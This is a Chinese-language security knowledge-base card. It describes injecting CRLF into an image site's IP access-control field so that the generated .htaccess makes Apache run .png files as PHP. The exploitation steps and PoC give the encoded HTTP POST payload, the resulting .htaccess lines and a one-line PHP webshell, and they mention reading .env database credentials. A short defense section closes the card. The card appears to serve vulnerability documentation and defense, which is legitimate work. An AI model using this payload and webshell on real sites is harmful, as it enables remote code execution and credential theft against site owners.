---
id: web-generic-crlf-htaccess-addtype-png-image-webshell
title: IP 访问控制配置写入 .htaccess 时 CRLF 注入：AddType/AddHandler 把 .png 当 PHP 解析，图片马上传变 webshell
type: scenario
domain: web
path: web/generic/crlf
technique: crlf-injection-htaccess-addtype-png-webshell
tags:
- crlf
- htaccess
- apache
- php
- file-upload
- webshell
- addtype
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1339
  verified_at: '2026-12-17T01:26:02+08:00'
  notes: 已对照原文与全部图片核对：Restrictions 的 Target 字段 %0d%0a CRLF 注入 .htaccess，AddType/AddHandler 使 .png 被 PHP 解析，Deny 0.0.0.0 的 403 页为 Apache/2.4.25 (Debian)，请求体 config[action]=2&config[after]=0&config[target]=... 与截图22-24一致，图片马执行 system 读 ../../../.env（截图25-26）；dedup 复核非同链；原文无受影响版本。
url: /docs/web/generic/crlf/web-generic-crlf-htaccess-addtype-png-image-webshell/
draft: false
kb_aliases:
- .htaccess CRLF 注入
- AddType png PHP 解析
- 图片马上传
- 访问控制 CRLF 注入
- htaccess AddHandler 图片马
- IP 限制配置注入
---

## 一句话结论

图片上传站点的「IP 访问控制」功能把管理员填写的 Allow/Deny 规则（Target 为 IP 或网段）写进 Apache 的 `.htaccess`：在 Target 中注入 CRLF（`%0d%0a`）即可追加 `AddType application/x-httpd-php .png` 与 `AddHandler application/x-httpd-php .png`，之后上传含 PHP 代码的 .png 图片马，访问时被 PHP 解析执行，得到 webshell。

## 原理

- 功能点：上传图片后可在 Restrictions 里增删规则：`Action`（Allow/Deny/…）+ `Target`（IP or range），提交参数形如 `config[action]=2&config[after]=0&config[target]=<target>`。
- 规则被服务端写入上传目录或站点目录的 Apache `.htaccess`（如 `Order allow,deny` / `Deny from <target>`）；Target 未过滤换行符。
- 在 Target 里放 `0.0.0.0%0d%0aAddType application/x-httpd-php .png%0d%0aAddHandler application/x-httpd-php .png`，服务端写入 `.htaccess` 时拆成多行，新增的 AddType/AddHandler 让 Apache 把 `.png` 交给 PHP handler。
- 验证方式：先设 `Deny 0.0.0.0` 看到 403 页（可识别 Apache/2.4.25 Debian），再用 CRLF 载荷后访问已有 .png，返回从图片变为 PHP 处理结果，说明 `.htaccess` 生效。
- 上传一个内容为 PHP 代码的图片（图片马），访问其 URL 即触发执行；从响应/后续命令执行可继续读 `.env` 里的数据库凭据。

## 触发条件

- 存在把用户输入（IP/域名/路径等）写入 `.htaccess` 的功能，且未过滤 CRLF。
- Apache 允许 `.htaccess` 生效（AllowOverride 包含 FileInfo 等）。
- 上传目录与 `.htaccess` 同目录或在其子目录，且允许上传图片类型。

## 利用步骤

1. 上传一张正常图片，记下其 URL 与所在目录。
2. 先在访问控制里设 `Deny 0.0.0.0`，访问图片确认 403，识别服务器为 Apache（同时说明规则确实写在 `.htaccess`）。
3. 提交带 CRLF 的 Target：
   `0.0.0.0%0d%0aAddType%20application%2Fx-httpd-php%20.png%0d%0aAddHandler%20application%2Fx-httpd-php%20.png`
4. 重新访问已上传的 .png 确认 .htaccess 生效（返回改为 PHP 处理结果）。
5. 上传含 `<?php … ?>` 的图片马并访问，执行系统命令（如读 `../../../.env` 取数据库凭据）。

## PoC

```http
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

config%5Baction%5D=2&config%5Bafter%5D=0&config%5Btarget%5D=0.0.0.0%0d%0aAddType%20application%2Fx-httpd-php%20.png%0d%0aAddHandler%20application%2Fx-httpd-php%20.png
```

```text
# target 解码后写入 .htaccess 的内容
0.0.0.0
AddType application/x-httpd-php .png
AddHandler application/x-httpd-php .png
```

```php
// 图片马内容
<?php echo system($_GET['chopper']); ?>
```

## 变体与关联

- 同类 .htaccess 利用：`web-generic-file-upload-htaccess-handler-override`（直接上传 .htaccess / SetHandler）、`web-generic-file-upload-htaccess-auto-append-php-filter-base64`、`web-generic-file-upload-htaccess-dotfile-chmod-glob-php-exec`；本卡是「配置表单 → 服务端生成 .htaccess」路径的 CRLF 注入，而非上传 .htaccess 本身。
- 变体：其它写入 `.htaccess` 的字段（RewriteRule 目标、跳转 URL、白名单域名）同样可按 CRLF 测试；也可注入 `php_value auto_prepend_file` 等。

## 检测与防御

- 把用户输入写入 `.htaccess` 前拒绝 `\r` `\n`；用结构化配置（服务端规则表）替代拼文件。
- 生产环境禁用 `.htaccess` 覆盖（AllowOverride None），或上传目录设 `php_admin_flag engine off`。
- 上传目录禁止 PHP 解析；文件内容校验；限制上传的扩展名与 Magic bytes。
